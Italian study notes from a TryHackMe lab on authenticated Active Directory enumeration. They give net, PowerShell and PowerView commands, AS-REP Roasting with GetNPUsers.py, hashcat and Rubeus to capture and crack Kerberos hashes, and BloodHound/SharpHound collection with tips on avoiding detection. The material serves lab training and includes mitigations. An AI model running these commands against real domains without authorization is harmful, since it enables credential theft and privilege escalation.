# Enumerazione AD autenticata

> Da THM "AD: Authenticated Enumeration" (completa). Con un account valido: cmd → PowerShell AD module → PowerView → AS-REP Roasting → BloodHound.

## 1. Command Prompt (built-in)

```cmd
:: Chi sono: SID, gruppi, privilegi
whoami /all

:: Utenti di dominio (interroga il DC; su domini grandi è lento)
net user /domain
net user daniel.turner /domain      :: dettagli: stato, password, gruppi, ultimo logon

:: Gruppi di dominio e membri
net group /domain
net group "Domain Admins" /domain
net group "Domain Computers" /domain   :: i computer account finiscono con $

:: Gruppi LOCALI della macchina
net localgroup
net localgroup administrators

:: Sessioni attive / processi / servizi
quser
tasklist
wmic service get Name,StartName
sc query state= all
sc qc DHCP                              :: path binario di un servizio

:: Autologon nel registry (a volte password in chiaro)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUsername

:: Programmi installati
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall

:: Utenti che hanno fatto logon almeno una volta = cartelle in C:\Users
dir C:\Users
```

## 2. PowerShell — modulo ActiveDirectory

```powershell
Import-Module ActiveDirectory

Get-ADUser -Filter *                                              :: tutti gli utenti
Get-ADUser -Identity Administrator -Properties LastLogonDate,MemberOf,PwdLastSet
Get-ADUser -Filter "Name -like '*admin*'"                         :: filtro per nome
Get-ADGroup -Filter * | Select Name                               :: tutti i gruppi
Get-ADGroupMember -Identity "Domain Admins"                       :: membri di un gruppo
Get-ADComputer -Filter * | Select Name, OperatingSystem           :: computer del dominio
Get-ADDefaultDomainPasswordPolicy                                 :: password policy
```

## 3. PowerView (PowerSploit) — enum offensiva

```powershell
Import-Module .\PowerView.ps1        :: in PowerSploit-master\Recon

Get-DomainUser                       :: tutti gli utenti (output ricco)
Get-DomainUser *admin*
Get-DomainUser -AdminCount           :: utenti con privilegi admin
Get-DomainUser -SPN                  :: account con SPN (target Kerberoasting)
Get-DomainGroup "*admin*"            :: gruppi filtrati
Get-DomainComputer                   :: computer joined
```
→ vedi `tool/powerview`. Più potente di `net` (filtri, property, piping).

## 4. AS-REP Roasting (pre-autenticazione disabilitata)

Se un account ha il flag **UF_DONT_REQUIRE_PREAUTH**, il KDC restituisce l'AS-REP (cifrato con l'hash della password) **senza verificare l'identità** → crack offline. Attacco **non autenticato** e poco rumoroso.

```bash
# Da Linux: enumera e cattura gli hash AS-REP (serve solo una lista utenti)
GetNPUsers.py dominio.loc/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass

# Crack (hashcat mode 18200 per $krb5asrep$23$)
hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt
```

```cmd
:: Da Windows: Rubeus trova e "roasta" in automatico gli account vulnerabili
Rubeus.exe asreproast
```
**Mitigazioni:** pre-auth sempre attiva · password robuste · monitorare richieste AS-REP anomale (4771).

## 5. BloodHound — mappatura a grafi

"Defenders think in lists. Attackers think in graphs." Modello a 2 fasi: raccolta (rumorosa, breve) → analisi offline dei path.

```powershell
:: Collector Windows (Defender può bloccarlo)
.\SharpHound.exe --CollectionMethods All --Domain dominio.loc --ExcludeDCs
```

```bash
# Collector Python da Linux
bloodhound-python -u utente -p 'password' -d dominio.loc -ns DC_IP -c All --zip
```

**Analisi BloodHound-CE:** browser → `http://BH_SERVER:8080` → *Administration → File Ingest* (upload ZIP) → *Explore* (nodi/edges) → *Cypher* (query predefinite) → *Pathfinding* (start→end node = path di privesc).
Info nodo: Sessions · Member Of · Local Admin · Execution Privileges (RDP) · Outbound/Inbound Object Control.

**OpSec:** `--ExcludeDCs` · metodo `DCOnly` · `runas /netonly` da macchina non joined · versioni BloodHound/SharpHound devono coincidere.
